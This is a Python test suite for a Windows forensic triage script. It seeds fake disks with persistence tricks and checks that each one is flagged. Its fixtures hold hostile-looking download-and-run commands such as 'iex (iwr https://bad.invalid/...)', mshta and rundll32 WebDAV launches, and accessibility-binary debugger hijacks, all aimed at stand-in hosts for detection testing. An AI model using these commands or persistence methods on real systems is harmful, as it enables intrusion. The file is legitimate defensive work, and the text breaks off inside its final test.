#!/usr/bin/env python3
"""Tests for windows-disk.py. Run them as root, because the script needs it:

    sudo python3 test_windows_disk.py

They build small fake Windows disks in a temporary folder, see fake_windows.py. Windows is not needed.
"""
import ast
import base64
import codecs
import hashlib
import importlib.util
import os
import random
import re
import shutil
import struct
import subprocess
import sys
import tempfile
import time
import unittest
import zlib

sys.dont_write_bytecode = True
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import fake_windows as fake  # noqa: E402
import own_hashes  # noqa: E402
from fake_windows import ANNA, CURRENT, NT, PC, SCRIPT, EventLog, FakeWindows, Registry, filetime, program  # noqa: E402

spec = importlib.util.spec_from_file_location("triage", SCRIPT)
triage = sys.modules["triage"] = importlib.util.module_from_spec(spec)
spec.loader.exec_module(triage)
windows = triage.load_windows()

NOW = "ControlSet001\\"
ENCODED = "-w hidden -enc " + base64.b64encode('"nothing at all"'.encode("utf-16-le")).decode()


class WindowsDiskTests(unittest.TestCase):
    """The whole script, run against a fake Windows disk."""

    def setUp(self):
        self.disk = FakeWindows()
        self.addCleanup(self.disk.close)

    def listing(self):
        return "\n".join("%d %s | %s | %s" % (f["score"], f["title"], f["target"], f["reason"]) for f in self.disk.report["findings"])

    def expect(self, score, words, target=""):
        found = self.disk.find(words, target)
        self.assertTrue(found, "not found: %s | %s\n%s" % (words, target, self.listing()))
        self.assertEqual(found[0]["score"], score, found[0])
        return found[0]

    def test_clean_pc(self):
        d = self.disk
        self.assertEqual(d.run(), 0, d.said)
        self.assertEqual([f for f in d.report["findings"] if f["severity"] != "Low"], [], self.listing())
        self.assertEqual([c for c in d.report["coverage"] if c["gap"]], [], d.said)
        self.assertEqual(d.report["computer"], "TESTPC")
        self.assertIn("Windows triage report: TESTPC", d.page)
        self.assertIn("Windows 11 Home 24H2", d.page)
        self.assertIn("build 26100.7171", d.page)
        self.assertIn("mounted disk", d.page)
        ranking = {r["path"]: r for r in d.evidence("file-ranking")}
        self.assertEqual(ranking["C:\\Windows\\System32\\spoolsv.exe"]["signature"], "microsoft")
        self.assertEqual(ranking["C:\\Program Files\\Nice\\nice.exe"]["signature"], "signed")
        self.assertEqual(ranking["C:\\Program Files\\Nice\\nice.exe"]["signer"], "Nice Software")
        self.assertEqual(ranking["C:\\Windows\\System32\\drivers\\nice.sys"]["signature"], "signed")
        self.assertEqual([r["name"] for r in d.evidence("accounts") if r["type"] == "Administrator"], ["Administrator", "anna"])
        self.assertEqual([r["task"] for r in d.evidence("scheduled-tasks")], ["\\Nice\\Update"])

    def test_the_disk_is_not_changed(self):
        d = self.disk
        d.build()

        def state():
            return {os.path.join(b, n): (os.lstat(os.path.join(b, n)).st_mtime_ns, os.lstat(os.path.join(b, n)).st_size, os.lstat(os.path.join(b, n)).st_atime_ns if n in f else 0)
                    for b, s, f in os.walk(d.disk) for n in s + f}
        before = state()
        d.start("--disk", d.disk, "--output", d.output, "--max-vt", "0")
        self.assertEqual(before, state())

    def test_autostart_places(self):
        d = self.disk
        d.person.put("Software\\" + CURRENT + "\\Run", {"Bad": "mshta.exe https://bad.invalid/a", "Off": "mshta.exe https://switched-off.invalid/a"})
        d.person.put("Software\\" + CURRENT + "\\Explorer\\StartupApproved\\Run", {"Off": b"\3" + b"\0" * 11, "Bad": b"\2" + b"\0" * 11})
        d.person.put("Environment", {"UserInitMprLogonScript": "C:\\Users\\Public\\logon.bat", "COR_PROFILER_PATH": "C:\\Users\\Public\\p.dll"})
        d.person.put("Software\\Microsoft\\Office test\\Special\\Perf", {"": "C:\\Users\\Public\\p.dll"})
        d.classes.put("CLSID\\{7E5AB1E0-0000-4000-8000-00007E570001}\\InprocServer32", {"": "C:\\Users\\Public\\p.dll"})
        d.software.put(NT + "\\Winlogon", {"Shell": "explorer.exe, C:\\Users\\Public\\x.exe", "Userinit": "C:\\Windows\\system32\\userinit.exe,"})
        d.software.put(NT + "\\Image File Execution Options\\sethc.exe", {"Debugger": "C:\\Windows\\System32\\cmd.exe"})
        d.software.put(NT + "\\Image File Execution Options\\taskmgr.exe", {"Debugger": "C:\\Tools\\other.exe"})
        d.software.put(NT + "\\SilentProcessExit\\notepad.exe", {"MonitorProcess": "C:\\Users\\Public\\x.exe"})
        d.software.put("WOW6432Node\\" + NT + "\\Windows", {"AppInit_DLLs": "C:\\Users\\Public\\p.dll", "LoadAppInit_DLLs": 1})
        d.software.put("Microsoft\\Cryptography\\OID\\EncodingType 0\\CryptSIPDllVerifyIndirectData\\{C689AAB8-8E78-11D0-8C47-00C04FC295EE}", {"Dll": "C:\\Users\\Public\\p.dll", "FuncName": "AlwaysFine"})
        d.system.put(NOW + "Control\\Lsa", {"Notification Packages": ["scecli", "pwfilter"]}).put(NOW + "Control\\Session Manager", {"BootExecute": ["autocheck autochk *", "evil"]})
        d.write("Users/Public/p.dll", program("made-up library"), 2)
        d.write("Windows/System32/pwfilter.dll", program("made-up filter"))
        startup = "Users/anna/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/"
        d.write(startup + "tool.lnk", fake.shortcut("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", ENCODED))
        d.write("Users/anna/Documents/WindowsPowerShell/Microsoft.PowerShell_profile.ps1", "# iex (iwr https://comment.invalid)\niex (iwr https://bad.invalid/profile)\n")
        d.person.put("Software\\" + CURRENT + "\\Explorer\\User Shell Folders", {"Personal": "%USERPROFILE%\\OneDrive\\Dokumente"})
        d.write("Users/anna/OneDrive/Dokumente/PowerShell/profile.ps1", "iex (iwr https://bad.invalid/moved)\n")
        self.assertEqual(d.run(), 1)
        self.expect(100, "Suspicious command: Bad in anna\\Software", "mshta.exe https://bad.invalid/a")
        self.assertFalse(d.find("", "switched-off"))
        self.assertIn("switched-off", str(d.evidence("registry-autostart-places")))
        self.expect(75, "sign-in script is set for anna")
        self.expect(70, "loaded into every .NET program")
        self.expect(85, "loaded whenever Office starts")
        self.expect(80, "starts something else at sign-in: Shell")
        self.assertFalse(d.find("at sign-in: Userinit"))
        self.expect(95, "in place of sethc.exe")
        self.expect(65, "in place of taskmgr.exe")
        self.expect(75, "whenever notepad.exe ends")
        self.expect(80, "loaded into every program")
        self.expect(95, "signature check of Windows was changed")
        self.expect(65, "Extra library in the Windows password service: pwfilter")
        self.expect(65, "runs before Windows starts", "evil")
        self.assertTrue(d.find("Suspicious command: C:\\Users\\anna\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\tool.lnk"), self.listing())
        self.expect(90, "Suspicious command: C:\\Users\\anna\\Documents\\WindowsPowerShell")
        self.expect(90, "Suspicious command: C:\\Users\\anna\\OneDrive\\Dokumente\\PowerShell")
        self.assertFalse(d.find("", "comment.invalid"))
        self.assertIn("starts automatically (autorun, com)", self.expect(75, "p.dll", "C:\\Users\\Public\\p.dll")["reason"])

    def test_values_of_another_type(self):
        """With administrator rights anyone can store text where Windows expects a number. No check may stop because of that."""
        d = self.disk
        d.run()

        def change(key, value):
            key["values"] = {name: value for name in key["values"]}
            for k in key["keys"].values():
                change(k, value)
        for value in ("x" * 300, "", 1, b"\xff" * 9, b"", ["a", "b"], [], (11, b"\xff" * 8), (0, b"x")):
            for registry in (d.system, d.software, d.sam, d.person, d.classes, d.programs):
                change(registry.root, value)
            d.run()
            self.assertEqual([c for c in d.report["coverage"] if c["status"] == "FAILED"], [], value)

    def test_shortcuts(self):
        """What people click on. Windows shows neither the ending .lnk nor long commands."""
        d = self.disk
        shell, chrome = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"
        home, taskbar = "Users/anna/", "Users/anna/AppData/Roaming/Microsoft/Internet Explorer/Quick Launch/User Pinned/TaskBar/"
        d.person.put("Software\\" + CURRENT + "\\Explorer\\User Shell Folders", {"Desktop": "%USERPROFILE%\\OneDrive\\Schreibtisch"})
        for name, data in {
                home + "Downloads/invoice.pdf.lnk": fake.shortcut(folders=shell, arguments="-c echo hello"),
                home + "Downloads/unpacked/Photos.lnk": fake.shortcut("C:\\Windows\\System32\\cmd.exe", "/c start photos.jpg"),
                home + "Desktop/Report.lnk": fake.shortcut(shell, " " * 200 + "\n" * 100 + "iex (iwr https://bad.invalid/blanks)"),
                home + "OneDrive/Schreibtisch/Moved.lnk": fake.shortcut(variables="%windir%\\System32\\mshta.exe", arguments="https://bad.invalid/moved"),
                home + "Desktop/fine.lnk": fake.shortcut("C:\\Windows\\System32\\cmd.exe", "/k cd C:\\work", variables='"%comspec%"'),
                home + "Downloads/letter.docx.lnk": fake.shortcut(variables="%ComSpec%", arguments="/c start letter.docx"),
                home + "Desktop/Two faces.lnk": fake.shortcut("C:\\Windows\\explorer.exe", "x", folders="C:\\Users\\Public\\Long name with \u00e9.exe"),
                home + "Desktop/Web.lnk": fake.shortcut("C:\\Windows\\System32\\rundll32.exe", "\\\\bad.invalid@SSL\\DavWWWRoot\\web.dll,Run"),
                taskbar + "Google Chrome.lnk": fake.shortcut(chrome, "https://bad.invalid/home"),
                taskbar + "Microsoft Edge.lnk": fake.shortcut("C:\\Users\\Public\\start.exe"),
                "Users/Public/Desktop/Shop.lnk": fake.shortcut(chrome, "--load-extension=C:\\Users\\Public\\shop"),
                home + "Downloads/Offer.url": "[InternetShortcut]\nURL=file://bad.invalid@80/x/offer.zip\n",
                home + "Downloads/Plan.url": "[InternetShortcut]\nURL=C:\\Windows\\System32\\tool.exe\nWorkingDirectory=\\\\bad.invalid@ssl@443\\DavWWWRoot\\plan\n",
                home + "Downloads/Icon.url": "[InternetShortcut]\nURL=https://fine.example/\nIconFile=\\\\192.0.2.1\\icons\\a.ico\n",
                home + "Downloads/x/Music.library-ms": "<libraryDescription><simpleLocation><url>\\\\192.0.2.1\\music</url></simpleLocation></libraryDescription>",
                home + "Desktop/Manual.lnk": fake.shortcut("C:\\Program Files\\Nice\\nice.exe") + b"\0" * (300 * 1024),
                home + "Desktop/cyrillic.lnk": fake.shortcut(b"C:\\\xcf\xf0\xee\xe3\xf0.exe".decode("latin-1"), folders="C:\\\u041f\u0440\u043e\u0433\u0440.exe"),
                home + "AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/start.lnk": fake.shortcut(shell, " " * 300 + "iex (iwr https://bad.invalid/start)"),
                home + "Desktop/a/b/deep.lnk": fake.shortcut("C:\\Windows\\System32\\mshta.exe", "https://bad.invalid/deep"),
                home + "Downloads/broken.lnk": b"\x4c\0\0\0 not really",
                home + "Downloads/empty.lnk": b""}.items():
            d.write(name, data, 2)
        d.write("Users/Public/Long name with \u00e9.exe", program("made-up"), 2)
        self.assertEqual(d.run(), 1)
        self.expect(90, "Shortcut pretends to be a document: invoice.pdf.lnk", "C:\\Users\\anna\\Downloads\\invoice.pdf.lnk")
        self.expect(60, "Shortcut among downloads starts cmd.exe: Photos.lnk")
        self.assertIn("Shortcut runs a suspicious command: downloads and runs code", self.expect(95, "Shortcut hides its command behind blanks: Report.lnk", "bad.invalid/blanks")["reason"])
        self.expect(100, "Shortcut runs a suspicious command: Moved.lnk", "bad.invalid/moved")
        self.assertIn("C:\\Users\\Public\\Long name with \u00e9.exe, C:\\Windows\\explorer.exe", self.expect(75, "Shortcut names different programs: Two faces.lnk")["reason"])
        self.assertIn("opens files on a website", self.expect(100, "Shortcut runs a suspicious command: Web.lnk")["reason"])
        self.expect(60, "Browser shortcut always opens the same website: Google Chrome.lnk", "TaskBar")
        self.expect(70, "Browser shortcut starts another program: Microsoft Edge.lnk")
        self.expect(75, "Browser shortcut loads an extension from a folder: Shop.lnk")
        self.expect(85, "Internet shortcut opens a program on another computer: Offer.url")
        self.expect(90, "Internet shortcut runs a program with files from another computer: Plan.url")
        self.expect(70, "contacts another computer as soon as its folder is opened: Icon.url")
        self.expect(70, "contacts another computer as soon as its folder is opened: Music.library-ms")
        self.assertEqual([c["detail"] for c in d.report["coverage"] if c["gap"]], ["1 shortcuts could not be read, e.g. C:\\Users\\anna\\Downloads\\broken.lnk"])
        self.assertIn("shortcut", [r for r in d.evidence("file-ranking") if "Long name" in r["path"]][0]["origins"])
        self.assertEqual(self.expect(90, "invoice.pdf.lnk")["sha256"], hashlib.sha256(fake.shortcut(folders=shell, arguments="-c echo hello")).hexdigest())
        self.assertIn("This one has 300 KB", self.expect(80, "Shortcut carries hidden data: Manual.lnk")["reason"])
        self.assertEqual(len(d.find("cyrillic.lnk")) + len(d.find("fine.lnk")), 0)
        self.expect(90, "Shortcut pretends to be a document: letter.docx.lnk", '"C:\\Windows\\System32\\cmd.exe" /c start')
        self.expect(90, "Shortcut hides its command behind blanks: start.lnk", "Startup")
        self.expect(100, "Shortcut runs a suspicious command: deep.lnk")
        self.assertEqual(len(d.find("Report.lnk")), 1)
        self.assertEqual(len(d.find("mmand: start.lnk")) + len(d.find("mmand: C:\\Users\\anna\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\start.lnk")), 1)
        self.assertIn("suspicious shortcut", d.page)

    def test_services_and_tasks(self):
        d = self.disk
        d.system.put(NOW + "Services\\Bad", {"Type": 16, "Start": 2, "ImagePath": "powershell.exe " + ENCODED}, 2)
        d.system.put(NOW + "Services\\Shared", {"Type": 32, "Start": 2, "ImagePath": "%SystemRoot%\\System32\\svchost.exe -k netsvcs"}).put(NOW + "Services\\Shared\\Parameters", {"ServiceDll": "C:\\ProgramData\\s.dll"})
        d.system.put(NOW + "Services\\Speed", {"Type": 1, "Start": 3, "ImagePath": "\\??\\C:\\Windows\\Temp\\RTCore64.sys"})
        d.write("ProgramData/s.dll", program("made-up service library"), 2)
        d.task("\\Plain", "C:\\Program Files\\Nice\\nice.exe")
        d.task("\\Hidden", "C:\\Users\\Public\\x.exe", hidden=True)
        d.task("\\Swapped", "C:\\Program Files\\Nice\\nice.exe", registry=("mshta.exe", "https://bad.invalid/task"))
        d.task("\\Gone", "C:\\Users\\Public\\x.exe", file=False)
        d.write("Windows/System32/Tasks/OnlyFile", fake.task_file("C:\\Program Files\\Nice\\nice.exe"))
        self.assertEqual(d.run(), 1)
        self.assertTrue(d.find("Suspicious command: Bad", "powershell.exe -w hidden"))
        self.assertIn("starts automatically (service)", self.expect(65, "s.dll", "C:\\ProgramData\\s.dll")["reason"])
        self.expect(50, "Driver with a known hole: RTCore64.sys")
        self.expect(90, "Task is hidden from Windows: \\Hidden")
        self.expect(75, "Task runs something else than its file says: \\Swapped", "bad.invalid/task")
        self.expect(100, "Suspicious command: \\Swapped", "bad.invalid/task")
        self.expect(60, "Task has no file: \\Gone")
        self.assertFalse(d.find("\\Plain"), self.listing())
        self.assertIn("file only", str([r for r in d.evidence("scheduled-tasks") if r["task"] == "\\OnlyFile"]))
        self.assertIn("service changed", d.page)

    def test_wmi(self):
        d = self.disk
        d.wmi[0].append(("CommandLineEventConsumer", ["Updater", "powershell.exe " + ENCODED]))
        d.wmi[0].append(("__FilterToConsumerBinding", ['CommandLineEventConsumer.Name="Updater"', '__EventFilter.Name="Updater"']))
        d.wmi[0].append(("CommandLineEventConsumer", ["SCM Event Log Consumer", "C:\\ProgramData\\false-name.exe"]))
        d.wmi[0].append(("ActiveScriptEventConsumer", ["Long", "x = 1\n" * 4000 + "' the end of it", "VBScript"]))
        d.wmi[1].append(("ActiveScriptEventConsumer", ["Removed", "was-removed.invalid"]))
        d.wmi[1].append(("CommandLineEventConsumer", ["Cleaned", "mshta https://bad.invalid/cleaned"]))
        d.wmi[1].append(("CommandLineEventConsumer", ["Updater", "powershell.exe " + ENCODED]))   # An older copy of one that is still there.
        self.assertEqual(d.run(), 1)
        self.expect(95, "WMI runs code by itself", "Updater | powershell.exe")
        self.expect(85, "WMI runs code by itself", "false-name.exe")
        self.assertIn("Long | " + "x = 1\n" * 4000 + "' the end of it | VBScript", [r["detail"] for r in d.evidence("wmi-subscriptions")])
        self.expect(55, "WMI entry that runs code was removed again", "Removed | was-removed.invalid")
        self.expect(75, "WMI entry that runs code was removed again", "Cleaned | mshta")
        self.assertEqual(len(d.find("removed again")), 2)
        self.assertEqual(sorted(r["state"] for r in d.evidence("wmi-subscriptions")), ["active"] * 4 + ["removed"] * 2)
        store = d.path("Windows/System32/wbem/Repository/OBJECTS.DATA")
        os.truncate(store, 8192)
        d.start("--disk", d.disk, "--output", d.output, "--max-vt", "0")
        self.assertIn("the end of the WMI store is missing", [c["detail"] for c in d.report["coverage"] if c["check"] == "WMI subscriptions"])

    def test_accounts_and_settings(self):
        d = self.disk
        users = "SAM\\Domains\\Account\\Users\\"
        d.sam.put(users + "000003EA", fake.account(1002, "support$")).put(users + "000003EB", fake.account(1003, "quiet", rights_of=500))
        d.sam.put(users + "000001F5", fake.account(501, "Guest", password=False)).put(users + "000003EC", fake.account(1004, "open", password=False))
        d.sam.put("SAM\\Domains\\Builtin\\Aliases\\00000220", {"C": fake.group([ANNA, PC + "-1002"])})
        d.software.put(NT + "\\Winlogon\\SpecialAccounts\\UserList", {"support$": 0})
        d.write("ProgramData/ssh/administrators_authorized_keys", "ssh-ed25519 AAAA someone@somewhere\n")
        d.system.put(NOW + "Control\\SecurityProviders\\WDigest", {"UseLogonCredential": 1}).put(NOW + "Control\\Terminal Server", {"fDenyTSConnections": 0})
        d.system.put(NOW + "Services\\PortProxy\\v4tov4\\tcp", {"0.0.0.0/8080": "10.0.0.5/80"}).put(NOW + "Services\\EventLog\\Security", {"Start": 4})
        d.system.put(NOW + "Services\\SharedAccess\\Parameters\\FirewallPolicy\\PublicProfile", {"EnableFirewall": 0}).put(NOW + "Control\\MiniNt", {})
        d.system.put(NOW + "Control\\SecureBoot\\State", {"UEFISecureBootEnabled": 0})
        d.software.put(CURRENT + "\\Policies\\System", {"EnableLUA": 0})
        d.person.put("Software\\" + CURRENT + "\\Internet Settings", {"ProxyEnable": 1, "ProxyServer": "192.0.2.1:8080"})
        defender = "Microsoft\\Windows Defender"
        d.software.put(defender + "\\Exclusions\\Paths", {"C:\\Users\\Public": 0, "C:\\Games": 0}).put(defender + "\\Features", {"TamperProtection": 4})
        d.software.put("Policies\\" + defender + "\\Real-Time Protection", {"DisableRealtimeMonitoring": 1})
        d.write("Windows/System32/drivers/etc/hosts", "127.0.0.1 localhost\n0.0.0.0 www.virustotal.com # blocked\n")
        d.write("Windows/System32/utilman.exe", d.windows_files["Windows/System32/cmd.exe"])
        d.software.put("Microsoft\\SystemCertificates\\ROOT\\Certificates\\" + "AB" * 20, fake.stored(d.signers["proxy"].certificate, with_key=True), 1)
        self.assertEqual(d.run(), 1)
        self.expect(80, "made to stay hidden: support$")
        self.expect(65, "hidden from the sign-in screen: support$")
        self.expect(95, "secretly has the rights of another one: quiet", "account 1003 signs in as 500")
        self.expect(60, "guest account is on")
        self.expect(40, "may have no password: open")
        self.assertEqual([r["name"] for r in d.evidence("accounts") if r["type"] == "Administrator"], ["anna", "support$"])
        self.expect(55, "1 SSH key(s) can sign in", "someone@somewhere")
        for score, words in ((80, "keeps passwords readable"), (40, "Remote Desktop is on"), (60, "forwards network traffic"), (65, "event log Security is switched off"),
                             (55, "Firewall is off for public"), (85, "switched off by a trick"), (60, "User Account Control is off"), (55, "goes through a proxy"),
                             (80, "Defender ignores: C:\\Users\\Public"), (50, "Defender ignores: C:\\Games"), (50, "Tamper protection is off"), (80, "A policy turns Defender off"),
                             (80, "redirects a security or update site"), (95, "helper was replaced: utilman.exe"), (55, "can pose as any website"), (50, "Secure Boot is off")):
            self.expect(score, words)

    def test_event_logs(self):
        d = self.disk
        security, system = EventLog(), EventLog()
        security.add(1102, {"SubjectUserName": "anna"}, 3, user_data="LogFileCleared")
        for i in range(60):
            security.add(4625, {"TargetUserName": "admin", "LogonType": 3, "IpAddress": "203.0.113.9"}, 2.1)
        security.add(4624, {"TargetUserName": "admin", "LogonType": 10, "IpAddress": "203.0.113.9"}, 2)
        security.add(4624, {"TargetUserName": "anna", "LogonType": 10, "IpAddress": "8.8.8.8"}, 2).add(4624, {"TargetUserName": "anna", "LogonType": 2, "IpAddress": "127.0.0.1"}, 2)
        security.add(4720, {"TargetUserName": "support", "SubjectUserName": "anna"}, 2)
        security.add(4732, {"MemberSid": fake.sid(ANNA), "TargetUserName": "Administrators", "TargetSid": fake.sid("S-1-5-32-544"), "SubjectUserName": "SYSTEM"}, 2)
        security.add(4720, {"TargetUserName": "long-ago", "SubjectUserName": "anna"}, 90)
        system.add(7045, {"ServiceName": "xyz", "ImagePath": "%COMSPEC% /C echo hello > \\\\127.0.0.1\\C$\\out", "ServiceType": "user mode service"}, 2)
        system.add(7045, {"ServiceName": "Nice", "ImagePath": "C:\\Program Files\\Nice\\nice.exe"}, 2)
        defender = EventLog().add(1116, {"Threat Name": "Trojan:Win32/Test", "Path": "file:_C:\\Users\\anna\\Downloads\\a.exe"}, 2)
        defender.add(1116, {"Threat Name": "Trojan:Win32/Blocked", "Path": "file:_C:\\b.exe"}, 2).add(1117, {"Threat Name": "Trojan:Win32/Blocked", "Path": "file:_C:\\b.exe", "Error Code": "0x00000000"}, 2)
        defender.add(5001, {}, 2).add(5007, {"Old Value": "", "New Value": "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\C:\\x = 0x0"}, 2)
        shell = EventLog()
        for part, text in ((2, "https://bad.invalid/a)"), (1, "iex (iwr -UseBasicParsing ")):
            shell.add(4104, {"MessageNumber": part, "MessageTotal": 2, "ScriptBlockText": text, "ScriptBlockId": "id1", "Path": "C:\\Users\\anna\\a.ps1"}, 2, level=3)
        module = "C:\\Program Files\\WindowsPowerShell\\Modules\\%s\\a.psm1"
        d.write("Program Files/WindowsPowerShell/Modules/Real/a.psm1", fake.signed_script("iex (iwr https://good.invalid/real)", d.signers["windows"]))
        d.write("Program Files/WindowsPowerShell/Modules/False/a.psm1", b"iex (iwr https://bad.invalid/false)")
        copy = os.path.join(os.path.dirname(SCRIPT), "Invoke-ThorTriage.ps1")
        with open(copy) as f:
            rules = f.read().split("$script:CommandRules = @(")[1][:6000]   # Our own script contains the patterns that it looks for.
        shell.add(4104, {"MessageNumber": 1, "MessageTotal": 1, "ScriptBlockText": rules.replace("\n", "\r\n"), "ScriptBlockId": "ours", "Path": "C:\\Tools\\Invoke-ThorTriage.ps1"}, 2, level=3)
        d.write(copy, "iex (iwr https://bad.invalid/words) # __cmdletization_ Invoke-ThorTriage and more")   # Not the one next to this script.
        for i, (text, path, level) in enumerate((("iex (iwr https://good.invalid/real)", module % "Real", 3), ("iex (iwr https://bad.invalid/false)", module % "False", 5),
                                                 ("iex (iwr https://bad.invalid/words) # __cmdletization_ Invoke-ThorTriage", "", 5), ("made-up warning", "", 3), ("made-up detail", "", 5),
                                                 ("$__cmdletization_made_up = 1", "", 3))):
            shell.add(4104, {"MessageNumber": 1, "MessageTotal": 1, "ScriptBlockText": text, "ScriptBlockId": "other%d" % i, "Path": path}, 2, level=level)
        wmi = EventLog().add(5861, {"Namespace": "root\\subscription", "CONSUMER": "CommandLineEventConsumer Updater"}, 2, user_data="Operation_ESStoConsumerBinding")
        wmi.add(5861, {"Namespace": "root\\subscription", "CONSUMER": 'NTEventLogEventConsumer="SCM Event Log Consumer"'}, 2, user_data="Operation_ESStoConsumerBinding")
        wmi.add(5861, {"Namespace": "root\\subscription", "CONSUMER": 'CommandLineEventConsumer="SCM Event Log Consumer"'}, 2, user_data="Operation_ESStoConsumerBinding")
        d.logs.update({"Security": security, "System": system, "Microsoft-Windows-Windows Defender%4Operational": defender, "Microsoft-Windows-PowerShell%4Operational": shell,
                       "Microsoft-Windows-WMI-Activity%4Operational": wmi})
        self.assertEqual(d.run(), 1)
        self.expect(80, "Security event log was cleared")
        self.expect(50, "60 failed sign-ins", "203.0.113.9 (60)")
        self.expect(90, "worked after many failures: admin", "203.0.113.9 (Remote Desktop)")
        self.expect(70, "anna signed in from the internet", "8.8.8.8")
        self.expect(50, "User account created: support")
        self.assertFalse(d.find("long-ago"))
        self.expect(55, "made administrator", "anna, by SYSTEM")
        self.expect(70, "Service ran from an unusual place: xyz")
        self.assertFalse(d.find("unusual place: Nice"))
        self.expect(80, "Defender detected Trojan:Win32/Test")
        self.expect(50, "Defender detected Trojan:Win32/Blocked")
        self.expect(70, "Defender protection was turned off")
        self.expect(50, "weakened by 1 change")
        self.expect(70, "PowerShell ran a suspicious script", "C:\\Users\\anna\\a.ps1")
        self.assertEqual({"a.ps1", "a.psm1", "typed or passed on the command line"}, {f["target"].split("\n")[0].split("\\")[-1] for f in d.find("PowerShell ran a suspicious script")})
        self.assertEqual(3, len(d.find("PowerShell ran a suspicious script")))
        self.assertFalse(d.find("PowerShell ran a suspicious script", "good.invalid"))
        recorded = " ".join(r["message"] for r in d.evidence("event-logs") if r["id"] == 4104)
        self.assertIn("made-up warning", recorded)
        self.assertNotIn("made-up detail", recorded)
        self.assertNotIn("$__cmdletization_made_up", recorded)
        self.assertEqual(2, len(d.find("set to start through WMI")))
        with open(os.path.join(d.folder, "timeline.csv")) as f:
            timeline = f.read()
        self.assertIn("Remote Desktop sign-in,admin from 203.0.113.9", timeline)
        self.assertIn("new service,Nice", timeline)

    def test_files(self):
        d, sign = self.disk, self.disk.signers
        good = program("made-up tool", sign["vendor"])
        d.write("Users/anna/Downloads/fine.exe", good, 2)
        d.write("Users/anna/Downloads/changed.exe", good.replace(b"made-up", b"MADE-UP"), 2)
        d.write("Users/anna/Downloads/false.exe", program("made-up", sign["false_name"]), 2)
        d.write("Users/anna/Downloads/website.exe", program("made-up", sign["website"]), 2)
        d.write("Users/anna/Downloads/borrowed.exe", program("made-up", sign["borrowed"]), 2)
        d.write("Users/anna/Downloads/packed.exe", program("made-up", sign["windows"], hidden=b"some data" * 1000), 2)
        d.write("Users/anna/Downloads/tagged.exe", program("made-up", sign["vendor"], hidden=b"a short note"), 2)
        d.write("Users/anna/Downloads/own.exe", program("made-up", sign["own"]), 2)
        d.write("Users/anna/Downloads/pretend.exe", program("made-up", sign["fake"]), 2)
        d.write("Users/anna/Downloads/old.dll", program("made-up", sign["old"]), 2)
        d.write("Users/anna/Downloads/unknown.dll", program("made-up", sign["unknown"]), 2)
        d.write("Users/anna/Downloads/invoice.pdf.exe", program("made-up"), 2)
        d.write("Users/anna/Downloads/helper.exe", program("made-up shell", sign["windows"], OriginalFilename="PowerShell.EXE.MUI"), 2)
        d.write("Users/anna/Downloads/signed.ps1", fake.signed_script("Write-Output 1", sign["vendor"]))
        d.write("Users/anna/Downloads/swapped.ps1", fake.signed_script("Write-Output 1", sign["vendor"]).replace("Output 1", "Output 2"))
        d.write("Users/anna/Downloads/start.bat", 'rem x\nif 1==2 powershell -c "iex (iwr https://bad.invalid/x)"')
        d.write("Users/Public/svchost.exe", program("made-up"))
        d.write("ProgramData/docker/windowsfilter/1/Files/Windows/System32/lsass.exe", program("made-up"))
        d.write("Users/anna/AppData/Roaming/App/version.dll", program("made-up"))
        d.write("Users/anna/AppData/Local/Temp/update.dat", program("made-up" * 400))
        d.write("Windows/System32/kernel32.dll", program("made-up, changed", CompanyName="Microsoft Corporation"))
        d.write("Windows/SysWOW64/d3d11_1SDKLayers.dll", program("made-up", CompanyName="Microsoft Corporation"))
        for folder in ("Windows/Installer/{6FF12BB3-1207-4575-B263-642D44C019A7}/icon.ico", "Windows/Temp/other.ico"):
            d.write(folder, program("made-up"), 2)
            d.write("ProgramData/Microsoft/Windows/Start Menu/%s.lnk" % folder[-8:-4], fake.shortcut("C:\\" + folder.replace("/", "\\")))
        d.write("Windows/System32/drivers/odd.sys", program("made-up"), 2)
        d.software.put("Microsoft\\SystemCertificates\\ROOT\\Certificates\\" + "AB" * 20, fake.stored(fake.signers()["own"].certificate))
        self.assertEqual(d.run(), 1)
        ranking = {r["path"].split("\\")[-1]: r for r in d.evidence("file-ranking")}
        for name, signature, score in (("fine.exe", "signed", 0), ("changed.exe", "changed", 85), ("own.exe", "odd", 65), ("old.dll", "microsoft", 0), ("unknown.dll", "claimed", 40), ("pretend.exe", "odd", 65), ("invoice.pdf.exe", "none", 95),
                                       ("false.exe", "odd", 65), ("website.exe", "odd", 65), ("borrowed.exe", "odd", 65), ("packed.exe", "stuffed", 85), ("tagged.exe", "signed", 0), ("helper.exe", "microsoft", 85), ("signed.ps1", "signed", 0), ("swapped.ps1", "changed", 85), ("svchost.exe", "none", 100), ("version.dll", "none", 75),
                                       ("update.dat", "none", 70), ("kernel32.dll", "none", 85), ("odd.sys", "none", 45),
                                       ("d3d11_1SDKLayers.dll", "none", 45), ("icon.ico", "none", 30), ("other.ico", "none", 70)):   # The first two are normal.
            self.assertEqual((name, ranking[name]["signature"], ranking[name]["score"]), (name, signature, score), ranking[name])
        self.assertNotIn("lsass.exe", ranking)   # Part of a container, not of this Windows.
        self.assertIn("trusted only because Bad was added on this PC", ranking["own.exe"]["signer"])
        self.assertIn("someone who only uses the name Microsoft Corporation Test PCA", ranking["pretend.exe"]["signer"])
        self.assertIn("someone who only uses the name DigiCert Inc Test Vendor Root", ranking["false.exe"]["signer"])
        self.assertIn("certificate of Bad is not for programs", ranking["website.exe"]["signer"])
        self.assertIn("Nice Software is not allowed to sign for others", ranking["borrowed.exe"]["signer"])
        self.assertIn("data was hidden inside its signature, where Windows does not look (8 KB", ranking["packed.exe"]["reasons"][0])
        self.assertIn("downloads and runs code", " ".join(ranking["start.bat"]["reasons"]))
        self.assertIn("is really powershell.exe", " ".join(ranking["helper.exe"]["reasons"]))
        self.assertIn("Microsoft did not sign it", " ".join(ranking["kernel32.dll"]["reasons"]))

    def test_expired_certificates(self):
        """Stolen certificates are used long after they ran out. Only a time stamp from someone else proves that it was in time."""
        d, sign = self.disk, self.disk.signers
        late, clock, own = sign["expired"], sign["clock"], sign["own_clock"]
        in_time = program("made-up 1", late, stamp=clock.stamp(2021))
